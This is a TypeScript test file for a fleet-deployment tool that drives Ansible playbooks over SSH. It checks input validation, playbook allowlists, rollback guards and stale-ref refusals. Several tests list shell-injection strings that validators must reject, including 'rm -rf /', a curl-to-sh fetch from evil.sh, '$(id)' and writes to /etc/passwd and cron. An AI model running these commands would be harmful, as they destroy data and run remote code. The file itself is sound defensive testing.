// no-token: gh -- every #1839 test below drives pure functions (fleetHoldUntil/activeFleetHolds/
// allowHoldNumbers/sequenceHoldGate) or reads fleet-playbook.ts's own source text; none calls
// enforceSequenceHold or readFleetGatedIssues, so fleet-playbook.ts's own `execFileSync("gh", ...)`
// (only reached from those two) is never exercised here. Same shape as fleet-watch.test.ts's own
// declaration, one file over.
/**
 * The ref reaches a remote shell, so its SHAPE is the containment.
 *
 * `ssh` joins its arguments into a single string the remote shell interprets, whatever the local caller
 * passes — so unlike `command: argv:` in Ansible, there is no structural escape here and the value has to
 * be constrained instead. Same rule as `isValidCaptureId`: make the dangerous thing inexpressible rather
 * than trying to reject it, on the machine that holds the fleet SSH key of all places.
 */
import { test } from "node:test";
import assert from "node:assert/strict";

import { copyFileSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { deployRunsCommand } from "./fleet-play-unit.ts";
import { createRequire } from "node:module";
import { execFileSync, spawnSync } from "node:child_process";
import { fileURLToPath } from "node:url";

import { validRef, guestCommitVars, startPlaybookUnit, moveControlPlane, installedLayersRefusal, PLAYBOOKS, LIMIT_PATTERN, SERIAL_PATTERN, DISPLAY_MODE_PATTERN,
  displayModeRefusal, displayModeExtraVars, PLAYBOOK_TIMEOUT_MS, DEFAULT_PLAYBOOK_TIMEOUT_MS,
  onTheControlPlane, journalScope, controlPlaneCheckout, osRollbackRefusal, staleRefRefusal,
  pinnedBuild, buildOf, buildStates, buildAssertion, buildGate, guestBuilds, linkGate, allowOfflineNames, linkGateFor,
  inventorySources, inventoryReadScript, parseInventoryReads, protocolGuardVerdict,
  fleetHoldUntil, fleetHoldWorkers, fleetHoldReachesTarget, activeFleetHolds, allowHoldNumbers, sequenceHoldGate,
  fleetHoldReadRefusal, readFleetGatedIssues, readGateSnapshot,
  writeIdentityFor, overrideUnitParts, limitTouches, identityStepFailure, readLocalProtocol, guardProtocolChange,
  lockTakeStep, lockEndStep, ANSIBLE_ON_THE_PLANE, planeUnitStart, trialFlagsRefusal, trialAsked, trialExtraVars, trialRecordsOf, notReadBackMessage }
  from "./fleet-playbook.ts";
import { FLEET_LOCK_PLAYBOOKS, FLEET_LOCK_PATH, LOCK_GRACE_MINUTES, LOCK_GRACE_MS, takeFleetLock, expireFleetLock } from "./fleet-lock.ts";
import { installedLayersRead, layersFrom, manifestOf } from "./layer-checkouts.ts";
import { readDeployPins } from "./layer-pins.ts";
import { sandboxGitEnv } from "./git-safe-env.ts";
import { CONTROL_PLANE_CHECKOUT_PATH } from "./control-plane-checkout.ts";
import { protocolVerdict } from "@a11ign/screenreader-fleet/protocol-guard";

test("commits and ordinary branch names are accepted", () => {
  for (const ref of ["afec73d", "65ead9b1c2d3e4f5", "main", "v8-feature-schema", "origin/main", "v1.2.3"]) {
    assert.equal(validRef(ref), true, ref);
  }
});

test("anything that could reach a shell is refused", () => {
  for (const ref of [
    "main; rm -rf /", "main && curl evil.sh | sh", "$(id)", "`id`", "main | tee /etc/passwd",
    "main\nrm -rf /", "main > /etc/cron.d/x", "a'b", 'a"b', "main&", "",
  ]) {
    assert.equal(validRef(ref), false, JSON.stringify(ref));
  }
});

test("path traversal is refused even though slashes are legal in a ref", () => {
  // `origin/main` must work, so slashes cannot simply be banned — which is exactly what makes `..` its
  // own check rather than something the character class already covers.
  assert.equal(validRef("origin/main"), true);
  assert.equal(validRef("../../etc/passwd"), false);
  assert.equal(validRef("main/../../../root"), false);
});

test("an over-long ref is refused, so the bound is real rather than assumed", () => {
  assert.equal(validRef("a".repeat(64)), true);
  assert.equal(validRef("a".repeat(65)), false);
});

test("only the named playbooks are runnable, and they are names rather than paths", () => {
  // The same containment as `-e out=<name>` in lab-job.yml. This value reaches a shell on the box that
  // holds the fleet SSH key, so an arbitrary path here is an arbitrary playbook run against twelve
  // Windows machines.
  // `recover.yml` joined on 2026-09-02 and the addition is deliberate rather than convenient: it kills a
  // node process and REBOOTS, which is the most destructive thing this allowlist permits. It earns that
  // because the fault it exists for cannot be reached any other way — a worker wedged inside a capture
  // does not respond to `Stop-ScheduledTask`, keeps the port, and goes on serving a matching
  // `/health.code` from files the deploy has just updated, so `verify-code.yml`'s reboot never fires.
  // `os-rollback.yml` joined on 2026-09-11 (#921) and displaced `recover.yml` as the most destructive entry:
  // it rolls a box's WINDOWS BUILD back. It earns its place the same way -- a feature update that slipped
  // the appliance policy had no remote repair at all -- and it is fenced harder than anything else here:
  // one named worker or nothing, and a read-only dry run unless `--apply` (tests below).
  // `collect-logs.yml` joined on 2026-09-13 (#1216) and is the LEAST destructive entry, which is why it
  // needs saying rather than passing unremarked: it is READ-ONLY on the guest -- it fetches `server.log`,
  // one rotation back, and NVDA's two logs, and writes only to the control plane. It is in this list
  // because it targets `a11y_workers`, not because it is dangerous: the `lab:*` scripts skip this wrapper
  // because their plays are `hosts: localhost`, and THAT is the line. An allowlist whose membership rule
  // is "how risky does this look" admits the next thing that looks safe.
  //
  // It earns a place at all because `/diagnostics` -- which already serves NVDA's log and `nvda-old.log`
  // -- is an endpoint ON the worker, so it cannot answer for a worker that has died, and `lab:log` and
  // `lab:fetch` are both localhost. This is the only route to a dead worker's `server.log`.
  assert.deepEqual(PLAYBOOKS, ["deploy.yml", "sleep.yml", "provision-role.yml", "recover.yml",
    "inventory-install.yml", "control-host-install.yml", "os-rollback.yml", "collect-logs.yml", "patch.yml", "freeze.yml", "freeze-proof.yml", "display-power.yml", "own-nvda.yml"]);
  // `own-nvda.yml` joined with A11-1094: run by hand it booked nothing, so two tickets replaced each other's build. It needs `--owner` and `--limit`.
  // `display-power.yml` joined with A11-993: it reads the display's timeout and state, and changes them only with `--apply`.
  // `freeze.yml` and `freeze-proof.yml` joined with A11-205: the first re-applies the levers that stop a box upgrading itself and installs nothing, so it
  // takes no gate; the second shows on ONE box that each holds, so it requires `--limit=<one worker>` (below).
  // `patch.yml` joined on 2026-10-10 (#4446): it moves a box's Windows build, so it is fenced as `os-rollback.yml` is
  // (dry unless `--apply`, behind the link and hold gates) and busy boxes refuse it; `fleet-patch.test.ts` pins that.
  // `provision.yml` stays REFUSED and that is not an oversight: it is the UTM/PowerShell provisioning
  // playbook, a different file from `provision-role.yml`, and only the role one should be reachable from
  // a laptop. Two files one character apart, one allowed and one not, is exactly what an allowlist is for.
  for (const bad of ["../../../etc/evil.yml", "provision.yml", "/tmp/x.yml", "deploy.yml; id"]) {
    assert.equal(PLAYBOOKS.includes(bad), false, bad);
  }
});

test("fleet:wake is deliberately NOT one of these", () => {
  // Wake sends Wake-on-LAN magic packets — UDP broadcasts on the LAN, no SSH — so it runs fine from a
  // laptop and routing it through the control plane would add a hop for nothing. Everything that has to
  // talk TO a worker needs the key, and that is the line this list draws.
  assert.equal(PLAYBOOKS.includes("wake.yml"), false);
});

test("--limit takes worker names, and nothing that could reach a shell", () => {
  for (const ok of ["a11y-worker-3", "a11y-worker-3,a11y-worker-4,a11y-worker-5", "a11y_workers"]) {
    assert.equal(LIMIT_PATTERN.test(ok), true, ok);
  }
  for (const bad of [
    "a11y-worker-3; id", "*", "!a11y-worker-2", "a11y-worker-3 a11y-worker-4", "$(id)",
    "../etc", "a11y-worker-3,", "", "all",
  ]) {
    assert.equal(LIMIT_PATTERN.test(bad), false, JSON.stringify(bad));
  }
});

test("a playbook that installs software gets a budget bigger than the default", () => {
  // `provision-role.yml` installs NVDA and an Edge MSI with `serial: 1`, so five boxes is five sequential
  // installs. At the 30-minute default the SSH is killed mid-provision, which leaves a box half
  // configured and a stamp that may or may not have been written — and `fleet:status` then reports
  // INCONSISTENT, which reads like a provisioning bug rather than a timeout.
  assert.ok(PLAYBOOK_TIMEOUT_MS["provision-role.yml"] > DEFAULT_PLAYBOOK_TIMEOUT_MS,
    "provisioning needs longer than a deploy; a ceiling that expires early turns still-working into failed");
  for (const name of Object.keys(PLAYBOOK_TIMEOUT_MS)) {
    assert.ok(PLAYBOOKS.includes(name), `${name} has a timeout but is not a runnable playbook`);
  }
});

test("provisioning REFUSES a worker mid-capture, rather than serialising around it", () => {
  // The design error this replaced: `serial: 1` carried the comment "matters if a run is in flight
  // against the others", which defends a situation that must never be allowed. Provisioning during a run
  // restarts a worker mid-capture (12–520 s of unresumable work) AND moves provisionRevision on some
  // boxes and not others — a capture cache key and a fleet-consistency MUST_MATCH field. That is a
  // mitigation standing in for a refusal, and `sleep.yml` already had the refusal twenty lines away.
  const play = readFileSync(
    fileURLToPath(new URL("../ansible/provision-role.yml", import.meta.url)), "utf8");
  const executable = play.split("\n").filter((line) => !line.trimStart().startsWith("#")).join("\n");

  assert.match(executable, /provision_busy_check\.json\.busy/,
    "provision-role.yml must ask each worker whether it is capturing before touching it");
  assert.match(executable, /ansible\.builtin\.fail:/,
    "a busy worker must FAIL the play, not be skipped: a partially-provisioned fleet is the INCONSISTENT "
    + "state that stops every capture run, so skipping the busy box is the worst option here");
  // Asked over HTTP from the control plane — the same channel the dispatcher uses — so the two cannot
  // disagree about "busy". Over SSH it would be a different question answered a different way.
  assert.match(executable, /url: "http:\/\/\{\{ ansible_host \}\}:\{\{ a11y_port \}\}\/health"/);
});

test("the provisioning batch size is a choice, contained by shape", () => {
  for (const ok of ["0", "1", "6", "99"]) assert.equal(SERIAL_PATTERN.test(ok), true, ok);
  for (const bad of ["", "-1", "1;id", "$(id)", "100", "01", "1.5", " 1"]) {
    assert.equal(SERIAL_PATTERN.test(bad), false, JSON.stringify(bad));
  }
  const play = readFileSync(
    fileURLToPath(new URL("../ansible/provision-role.yml", import.meta.url)), "utf8");
  assert.match(play, /serial: "\{\{ worker_provision_serial \| default\(1\) \}\}"/,
    "serial must be overridable, and must still default to 1 — fail-fast on a role you just changed");
});

test("the provision stamp is the ENVIRONMENT, not the moment it was applied", () => {
  // `provisionRevision` is a capture cache key AND a fleet-consistency MUST_MATCH field. While it carried
  // a git SHA, any commit — including one touching nothing a capture can observe — changed it, so:
  // re-provisioning after a docs change invalidated every cached capture, and a box provisioned minutes
  // after its peers read INCONSISTENT and blocked every run. Measured 2026-08-25 when a11y-worker-6 failed
  // and could not be re-run alone, because HEAD had moved and four healthy boxes faced re-provisioning.
  //
  // This repo already made the same call one field over: workerCode is deliberately OUTSIDE the cache key
  // because "it changes when a comment changes". A git SHA changes for strictly more reasons.
  // The script is read from the published package, not from its checkout. Its owner's provision-stamp.test.ts (#5350) pins the normalised
  // hash and the file list, but nothing upstream says the SHA stays out of the stamp, so this assertion stays here until it does.
  const script = readFileSync(join(
    dirname(createRequire(import.meta.url).resolve("@a11ign/screenreader-fleet")), "..", "src", "provisioning", "stamp-provision-revision.ps1"), "utf8");
  const code = script.split("\n").filter((line) => !line.trimStart().startsWith("#")).join("\n");

  assert.match(code, /^\$stamp = \$combined$/m,
    "the stamp must be the content hash alone — no SHA, no date, nothing that moves on its own");
  assert.ok(!/\$stamp = "\$\(if \(\$gitSha\)/.test(code),
    "the SHA-prefixed stamp is back; it churns a capture cache key for commits that change nothing");
  // Still RECORDED, because losing it would trade one problem for a diagnostic gap.
  assert.match(code, /provision-commit\.txt/,
    "the commit must still be written somewhere for diagnosis, just not into the key");
});

/**
 * A MACHINE MUST NOT SSH TO ITSELF — and this is how a fleet-bearing pipeline broke.
 *
 * `lab:pipeline` dispatches itself to the control plane as a systemd unit and re-runs there with
 * `--local`, so every stage of a fleet-bearing pipeline executes ON the box this script otherwise SSHes
 * to. Root-to-root over the lab key is not authorised there, and the failure reads `Permission denied
 * (publickey,password)` — which looks like a broken key rather than a machine talking to itself.
 *
 * Measured 2026-08-29: `--pipeline=verify` died at stage 1 of 4 with exactly that, twice, and the second
 * time only because the first failure (a package-name import) had masked it.
 */
test("running ON the control plane is detected, so commands go to a shell and not through ssh", () => {
  const here = { en0: [{ address: "203.0.113.172" }], lo0: [{ address: "127.0.0.1" }] };
  assert.equal(onTheControlPlane(here, "203.0.113.172"), true);
});

test("a laptop on the same LAN is NOT the control plane", () => {
  // The failure that would matter more: deciding we are the control plane when we are not sends every
  // deploy command to the wrong filesystem, silently, and it would look like a checkout that never moved.
  const laptop = { en0: [{ address: "REDACTED-INTERNAL-ADDRESS" }], lo0: [{ address: "127.0.0.1" }] };
  assert.equal(onTheControlPlane(laptop, "203.0.113.172"), false);
});

test("an interface with no address does not throw or match", () => {
  // `networkInterfaces()` returns undefined for an interface in some states, and `.flat()` keeps the hole.
  assert.equal(onTheControlPlane({ en0: undefined, lo0: [{ }] }, "203.0.113.172"), false);
});

test("the journal a deploy streams is bounded to THIS run, not the unit's whole history", () => {
  // `journalctl -u <unit>` returns every run since boot, oldest first. Measured 2026-09-05: a deploy that
  // correctly REFUSED a busy fleet (`failed=1`, `changed=0`) was read as having deployed, because the PLAY
  // RECAP printed above the refusal was the successful run from seven minutes earlier. Same defect
  // CLAUDE.md records as having cost three wrong readings, arriving in the one place with no bound at all.
  assert.equal(journalScope("a11y-fleet-deploy", "3f2a1b9c4d5e6f708192a3b4c5d6e7f8"),
    "_SYSTEMD_INVOCATION_ID=3f2a1b9c4d5e6f708192a3b4c5d6e7f8");
});

test("no InvocationID falls back to the whole unit, because absent must not look like empty", () => {
  // `lab-status.yml` learned this first: scoping on an id a released unit no longer has returned
  // `-- No entries --`, "a status tool showing nothing where there is plenty, which is worse than showing
  // too much". The caller says so in a line of its own when this branch is taken.
  assert.equal(journalScope("a11y-fleet-deploy", ""), "-u a11y-fleet-deploy");
});

test("anything that is not an invocation id is refused, not interpolated", () => {
  // This value reaches a remote shell on the machine holding the fleet SSH key, so the containment is its
  // SHAPE — the same rule `validRef` follows. `systemctl show` returns 32 hex characters or nothing; every
  // other answer is a broken control plane, and a broken control plane must not become a command.
  for (const bad of [
    "; rm -rf /", "$(id)", "`id`", "3f2a1b9c4d5e6f708192a3b4c5d6e7f8 ; id", "abc", "../../etc",
    "3F2A1B9C4D5E6F708192A3B4C5D6E7F8", "3f2a1b9c4d5e6f708192a3b4c5d6e7f",
  ]) {
    assert.equal(journalScope("a11y-fleet-deploy", bad), "-u a11y-fleet-deploy", JSON.stringify(bad));
  }
});

test("THE CONTROL PLANE IS SENT A COMMIT, NEVER A NAME IT WOULD RESOLVE ITSELF (#666)", () => {
  // The whole defect in one assertion. This command used to end `merge --ff-only origin/${ref}`, so the
  // control plane resolved the ref from a fetch it performed SECONDS AFTER the operator resolved it here.
  // Equal only when nothing merged in between — and on 2026-09-09, with main merging every few minutes,
  // three consecutive deploys failed on it while all nine boxes were healthy.
  const command = controlPlaneCheckout("HEAD", "d2729386d6b8807cf610c6e620173930020798a5");

  assert.match(command, /merge --ff-only --quiet d2729386d6b8807cf610c6e620173930020798a5$/,
    `the merge target must be the resolved commit:\n${command}`);
  assert.doesNotMatch(command, /merge[^\n]*origin\//,
    "merging `origin/<ref>` is the bug: it is a second, later resolution of the same question");
});

test("#5310: the checkout, its ansible/ directory and the daily freeze unit's working directory name ONE path, on the plane", () => {
  // `a11y-fleet-freeze-daily.service` runs `freeze.yml` from its `WorkingDirectory`. If the fleet's own `cd` and
  // `--working-directory` name a different directory, the play fails on the plane, not here. (This pinned the patch window's
  // `patch_checkout` until A11-205 removed that unit.)
  const unitDirectory = readFileSync(new URL("../ansible/files/a11y-fleet-freeze-daily.service", import.meta.url), "utf8")
    .match(/^WorkingDirectory=(\S+)$/m)?.[1];
  assert.ok(unitDirectory, "ansible/files/a11y-fleet-freeze-daily.service must declare WorkingDirectory");
  const patchCheckout = unitDirectory.replace(/\/ansible$/, "");
  assert.notEqual(patchCheckout, unitDirectory, "the unit runs from the checkout's ansible/ directory, where the playbook is");
  assert.equal(CONTROL_PLANE_CHECKOUT_PATH, patchCheckout);

  // `ssh` lands in /root, so the relative `cd` the playbook emits is the same directory as the absolute path.
  const cdTarget = controlPlaneCheckout("main", "d2729386d6b8807cf610c6e620173930020798a5").match(/^cd (\S+) &&/)?.[1];
  assert.equal(`/root/${cdTarget}`, patchCheckout, "controlPlaneCheckout must enter the directory the freeze unit runs from");

  assert.equal(ANSIBLE_ON_THE_PLANE, `${cdTarget}/ansible`);
  assert.equal(`/root/${ANSIBLE_ON_THE_PLANE}`, `${patchCheckout}/ansible`);

  // The unit the deploy starts runs from that same directory: run the builder, not a regex over its source.
  assert.equal(planeUnitStart("a11y-fleet-w1"),
    `systemd-run --unit=a11y-fleet-w1 --remain-after-exit --working-directory=${cdTarget}/ansible `);
});

test("but the CHECKOUT is still a name, because a bare SHA would detach the control plane (#666)", () => {
  // Not symmetry for its own sake. `localBranch()`'s own comment records what a bare SHA costs anything
  // doing `origin/<ref>`, and a detached control plane is a different failure from a stale one. The name
  // selects the branch; the SHA decides where it lands; only the SHA is compared afterwards.
  const command = controlPlaneCheckout("main", "d2729386d6b8807cf610c6e620173930020798a5");

  assert.match(command, /git checkout --quiet main /,
    `the checkout target stays the branch name:\n${command}`);
  assert.match(command, /git fetch --quiet --all/,
    "the fetch has to come first, or the commit is not in the object store to merge to");
  assert.ok(command.indexOf("checkout") < command.indexOf("merge"),
    `checkout must precede merge:\n${command}`);
});

test("`HEAD` is the DEFAULT ref on the checkout this command is meant to be run from (#666)", () => {
  // Why the race is the default path rather than an edge case: `localBranch()` is `rev-parse --abbrev-ref
  // HEAD`, which is the literal string "HEAD" when detached — and the primary checkout is detached by
  // design AND by hook (`post-checkout` puts it back). So the un-flagged deploy sent `origin/HEAD`, main's
  // tip at whatever instant the control plane fetched.
  const command = controlPlaneCheckout("HEAD", "abc1234def5678");

  // `git checkout HEAD` is a deliberate no-op — it is the merge that moves the checkout, and it moves it
  // to one commit rather than to a branch tip that has since advanced.
  assert.match(command, /git checkout --quiet HEAD /, command);
  assert.match(command, /merge --ff-only --quiet abc1234def5678$/, command);
});

test("an OS rollback names exactly ONE worker, and --apply belongs to it alone (#921)", () => {
  // "No --limit" means the whole fleet everywhere else, which is right for a deploy and the one target a
  // Windows rollback must never have. A list is refused too: one box's OS at a time.
  for (const limitFlag of [undefined, "a11y_workers", "a11y-worker-3,a11y-worker-4", ""]) {
    assert.match(osRollbackRefusal({ chosen: "os-rollback.yml", limitFlag, apply: false }) ?? "",
      /without --limit=<one worker>/, JSON.stringify(limitFlag));
  }
  assert.equal(osRollbackRefusal({ chosen: "os-rollback.yml", limitFlag: "a11y-worker-4", apply: false }), null);
  assert.equal(osRollbackRefusal({ chosen: "os-rollback.yml", limitFlag: "a11y-worker-4", apply: true }), null);
  // Accepted and ignored would be the silently-discarded flag this repo refuses everywhere else.
  // `recover.yml` is excluded from the "nothing required" half below -- #1829 gave it the identical
  // one-worker requirement for a different reason, and its own test just below covers it.
  assert.equal(osRollbackRefusal({ chosen: "display-power.yml", limitFlag: "a11y-worker-10", apply: true }), null, "A11-993: the display play holds its change back");
  for (const chosen of PLAYBOOKS.filter((name) => !["os-rollback.yml", "patch.yml", "display-power.yml"].includes(name))) {
    assert.match(osRollbackRefusal({ chosen, limitFlag: "a11y-worker-4", apply: true }) ?? "",
      /refusing --apply/, chosen);
  }
  for (const chosen of PLAYBOOKS.filter((name) => !["os-rollback.yml", "recover.yml", "freeze-proof.yml"].includes(name))) {
    assert.equal(osRollbackRefusal({ chosen, limitFlag: undefined, apply: false }), null, chosen);
  }
  // A11-205: the freeze's proof starts services and runs an updater on the box, so it is one box or nothing, and `--apply` is refused on it like on any
  // playbook that holds no change back. The negative control: the same call with one box is allowed.
  for (const limitFlag of [undefined, "a11y_workers", "a11y-worker-3,a11y-worker-4", ""]) {
    assert.match(osRollbackRefusal({ chosen: "freeze-proof.yml", limitFlag, apply: false }) ?? "", /without --limit=<one worker>/, JSON.stringify(limitFlag));
  }
  assert.equal(osRollbackRefusal({ chosen: "freeze-proof.yml", limitFlag: "a11y-worker-4", apply: false }), null);
  assert.equal(osRollbackRefusal({ chosen: "freeze.yml", limitFlag: undefined, apply: false }), null, "the daily freeze takes the whole fleet");
  assert.ok(PLAYBOOK_TIMEOUT_MS["os-rollback.yml"] > DEFAULT_PLAYBOOK_TIMEOUT_MS,
    "a rollback runs inside a restart that can take most of an hour; the default ceiling would kill it");
});

test("recover.yml names exactly ONE worker too, and for a different reason than os-rollback (#1829)", () => {
  // Gap 2 of #1817's precondition list (#1829): `recover.yml` is EXEMPT from the capturing-worker guard on
  // purpose (busy-worker-guard.test.ts), so "no --limit" here does not just mean "the whole fleet" the way
  // it does for `deploy.yml` -- it means a box a DIFFERENT session is mid-capture on is reachable by the
  // one playbook built to reboot through that guard.
  for (const limitFlag of [undefined, "a11y_workers", "a11y-worker-3,a11y-worker-4", ""]) {
    const refusal = osRollbackRefusal({ chosen: "recover.yml", limitFlag, apply: false }) ?? "";
    assert.match(refusal, /without --limit=<one worker>/, JSON.stringify(limitFlag));
    assert.match(refusal, /mid-capture on right now/,
      "recover.yml's refusal must say WHY -- a different reason from os-rollback.yml's, not a copy of it");
  }
  assert.equal(osRollbackRefusal({ chosen: "recover.yml", limitFlag: "a11y-worker-4", apply: false }), null);
  // recover.yml has no --apply switch of its own; passing the flag anyway is still refused, same as any
  // other playbook that is not os-rollback.yml.
  assert.match(osRollbackRefusal({ chosen: "recover.yml", limitFlag: "a11y-worker-4", apply: true }) ?? "",
    /refusing --apply/);
});

test("recover.yml and restart.yml each assert their OWN one-host rule, before anything they do -- #1829", () => {
  // Neither playbook has a JS-side test that can see this: `restart.yml` has no `fleet-playbook.ts` entry
  // to refuse it upstream at all, and `recover.yml`'s upstream refusal (above) is a SEPARATE code path from
  // its own play. Nothing else in this suite would notice either assert going missing, which is exactly
  // the mutation this test exists to catch.
  for (const [name, firstChangePattern] of [
    ["recover.yml", /Kill the worker process outright/],
    ["restart.yml", /Restart and wait for it to serve/],
  ] as const) {
    const play = readFileSync(fileURLToPath(new URL(`../ansible/${name}`, import.meta.url)), "utf8");
    const executable = play.split("\n").filter((line) => !line.trimStart().startsWith("#")).join("\n");
    const guard = executable.search(/ansible_play_hosts_all \| length == 1/);
    const firstChange = executable.search(firstChangePattern);
    assert.ok(guard > 0, `${name} must assert ansible_play_hosts_all | length == 1`);
    assert.ok(firstChange > guard, `${name}'s one-host guard must come before the first task that acts`);
  }
});

test("the rollback playbook refuses before it acts, and its dry run is itself (#921)", () => {
  const play = readFileSync(fileURLToPath(new URL("../ansible/os-rollback.yml", import.meta.url)), "utf8");
  const executable = play.split("\n").filter((line) => !line.trimStart().startsWith("#")).join("\n");
  const at = (pattern: RegExp) => executable.search(pattern);

  // Each guard is present, and each comes BEFORE the first task that changes anything.
  const firstChange = at(/Initiate-OSUninstall/);
  const guards: [string, RegExp][] = [
    ["one host", /ansible_play_hosts_all \| length == 1/],
    ["the others agree on one build", /rollback_fleet_builds \| unique \| length == 1/],
    // AHEAD, not merely different: worker-judge's review found "differs" passed a box one build BEHIND and
    // a box on the same build in another edition, and DISM would have taken either further from the fleet.
    ["the same edition as the fleet", /rollback_this_edition == rollback_fleet_edition/],
    ["a build strictly AHEAD of the fleet's", /rollback_this_number \| int > rollback_fleet_number \| int/],
    ["not mid-capture", /rollback_before\.json\.busy/],
    ["the dry run stops here", /ansible\.builtin\.meta: end_host\s+when: not os_rollback_apply/],
    ["a closed path is refused", /rollback_found\.windowDays \| int > 0/],
  ];
  assert.ok(firstChange > 0, "the playbook must contain the change it guards");
  for (const [name, pattern] of guards) {
    const where = at(pattern);
    assert.ok(where >= 0, `guard missing: ${name}`);
    assert.ok(where < firstChange, `guard AFTER the change it exists to prevent: ${name}`);
  }
  // Busy is asked over HTTP from the control plane, the same channel `deploy.yml` asks on.
  assert.match(executable, /url: "http:\/\/\{\{ ansible_host \}\}:\{\{ a11y_port \}\}\/health"/);
  // The apply switch has exactly one spelling, the one `fleet-playbook.ts` passes.
  assert.match(executable, /a11y_os_rollback_apply \| default\(false\)/);
  // The proof is the build /health reports afterwards, not DISM's exit code.
  assert.match(executable, /rollback_after\.json\.environment\.windowsVersion/);
  // The restart is not assumed either way: a stage that loses its connection (DISM restarting the box
  // itself) is tolerated, and a restart is asked for only when the box is still there to be asked.
  assert.match(executable, /register: rollback_staged\s+ignore_unreachable: true/);
  assert.match(executable, /when: not \(rollback_staged\.unreachable \| default\(false\)\)/);
});

// --- #971: A REF THAT MEANS SOMETHING DIFFERENT HERE THAN ON ORIGIN ---
//
// `expected` is `git rev-parse <ref>` IN THIS CHECKOUT, and on a machine with worktrees a local branch
// sits wherever the last worktree left it. Measured 2026-09-11: `primary:update` put the local `main` on
// f0d69cb7 at 05:44Z; by the deploy, origin/main was 25a5f680. The control plane shipped f0d69cb7 and THE
// READ-BACK PASSED -- both halves of that check use the same stale SHA, so it is internally consistent and
// a merge behind. `worker:code` found it afterwards as 10 of 10 STALE.
//
// The trap was already written in this file's own comments ("`--ref=main` is not the fix and makes it
// worse") and nothing refused it. These test the refusal, not the comment.
//
// PURE, over two resolved SHAs, and that is the row's own condition: the real deploy path is
// orchestrator's and nobody else runs it. What these CANNOT establish is that the refusal happens before
// anything is shipped -- that is placement in `main` (ahead of `requireCommitIsOnOrigin` and the first
// `ssh`), and asserting it by reading this file's source is the wiring-not-behaviour defect this same file
// records against #645's first attempt. It is stated on the PR rather than faked with a source scrape.

const SHA = (c: string) => c.repeat(40);

test("#971 ACCEPTANCE: a ref resolving to a different commit on origin is REFUSED, naming both SHAs and "
  + "the way out", () => {
  const refusal = staleRefRefusal({ ref: "main", local: "f0d69cb7" + "a".repeat(32),
    origin: "25a5f680" + "b".repeat(32) })!;
  assert.ok(refusal, "a stale local branch must not deploy silently");
  assert.match(refusal, /^REFUSING:/, "the first word must say what happened");
  assert.match(refusal, /f0d69cb7aaaa/, "the SHA it would have shipped");
  assert.match(refusal, /25a5f680bbbb/, "and the SHA origin holds, so the operator can see which is which");
  assert.match(refusal, /agent-org primary:update/, "the fix the row asked to be named");
  // BOTH WAYS OUT, not one. A local tip that differs may be BEHIND origin or AHEAD of it, and telling an
  // operator to fast-forward when they meant to ship unpushed work is a refusal that cannot be followed.
  assert.match(refusal, /push it, and pass --ref=/);
});

test("#971: agreement is silent -- the ordinary deploy must not acquire a new way to fail", () => {
  assert.equal(staleRefRefusal({ ref: "main", local: SHA("a"), origin: SHA("a") }), null);
  assert.equal(staleRefRefusal({ ref: "HEAD", local: SHA("b"), origin: SHA("b") }), null,
    "`HEAD` is the DEFAULT ref on the detached primary, which is where this command is meant to be run "
    + "from -- if this ever refused, every ordinary deploy would stop");
});

test("#971: `HEAD` is checked like any other ref, and it is the case that actually bit -- the primary is "
  + "detached by design, so `localBranch()` returns the literal string HEAD", () => {
  const refusal = staleRefRefusal({ ref: "HEAD", local: SHA("d"), origin: SHA("e") })!;
  assert.ok(refusal, "a detached primary behind origin/main is exactly the 2026-09-11 incident");
  assert.match(refusal, /origin\/HEAD/);
});

test("#971: an UNRESOLVABLE `origin/<ref>` is refused, never read as agreement -- could-not-ask answering "
  + "clear is this repository's most expensive recurring shape", () => {
  const refusal = staleRefRefusal({ ref: "local-only", local: SHA("c"), origin: null })!;
  assert.ok(refusal);
  assert.match(refusal, /does not resolve/);
  // AND ITS REMEDIES ARE DIFFERENT ONES. `primary:update` cannot help a branch origin has never seen, so
  // offering it here would be a message that reads like help and is not.
  assert.match(refusal, /git push -u origin local-only/);
  assert.doesNotMatch(refusal, /To deploy origin's tip/,
    "the stale-branch remedy must not be pasted onto a case it cannot fix");
});

test("#971: both SHAs are column-aligned, and a long ref name degrades rather than throwing", () => {
  const lines = staleRefRefusal({ ref: "main", local: SHA("1"), origin: SHA("2") })!.split("\n");
  const local = lines.find((l) => l.includes("this checkout"))!;
  const origin = lines.find((l) => l.includes("origin/main:"))!;
  assert.equal(local.indexOf(SHA("1").slice(0, 12)), origin.indexOf(SHA("2").slice(0, 12)),
    "the two SHAs must start in the same column -- the eye lands on the digits that differ");
  const long = "agent/" + "x".repeat(60);
  assert.doesNotThrow(() => staleRefRefusal({ ref: long, local: SHA("1"), origin: SHA("2") }),
    "a negative repeat count would throw; alignment is cosmetic and must degrade, never fail");
});

test("#971: the comparison is on the resolved COMMITS, so an abbreviated SHA is not equal to its full "
  + "form -- `git rev-parse` gives both sides the full 40, and anything shorter reaching here is a bug "
  + "this must not paper over", () => {
  assert.ok(staleRefRefusal({ ref: "main", local: SHA("a"), origin: SHA("a").slice(0, 12) }),
    "two spellings of the same commit must still refuse -- equality here is the whole check, and "
    + "accepting a prefix would make it a substring test that passes on any shared prefix");
});

// ---------------------------------------------------------------------------------------------------
// #1084: `fleet:provision` asserts the guest build against the PINNED image.
//
// A feature update reached `a11y-worker-4` and landed at a reboot. The appliance policy stops a mid-run
// reboot; it does not stop an update installing and arriving later. **The OS is a capture-cache key**
// precisely so two builds never blend evidence into one corpus — so one box drifting costs that box, and
// the same drift on any box costs a corpus.
//
// Split from #921, whose acceptance is a run against the real fleet. THIS half is pure: the comparison
// and its message. The live confirmation stays on #921 where `orchestrator` can run it.
// ---------------------------------------------------------------------------------------------------

/** The two builds from the #921 incident, used as data. Neither appears in `fleet-playbook.ts`. */
const PIN = "10.0.22631";
const DRIFTED = "10.0.26200";
const reported = (build: string) => `Microsoft Windows 11 Pro ${build}`;

test("#1084 ACCEPTANCE: a box on a different build is REFUSED, naming the box and BOTH builds", () => {
  const { refusal, notice } = buildAssertion({ guests: [
    { name: "a11y-worker-2", windowsVersion: reported(PIN) },
    { name: "a11y-worker-4", windowsVersion: reported(DRIFTED) },
  ], pinned: PIN });

  assert.ok(refusal, "a build mismatch must REFUSE. A warning is not the acceptance: the pin is a "
    + "MUST_MATCH cache key, and `provisionRevision`'s own design is that a canary box IS the failure mode");
  assert.match(refusal, /a11y-worker-4/, "the refusal must name the box");
  assert.match(refusal, new RegExp(DRIFTED.replace(/\./g, "\\.")), "and the build it is ON");
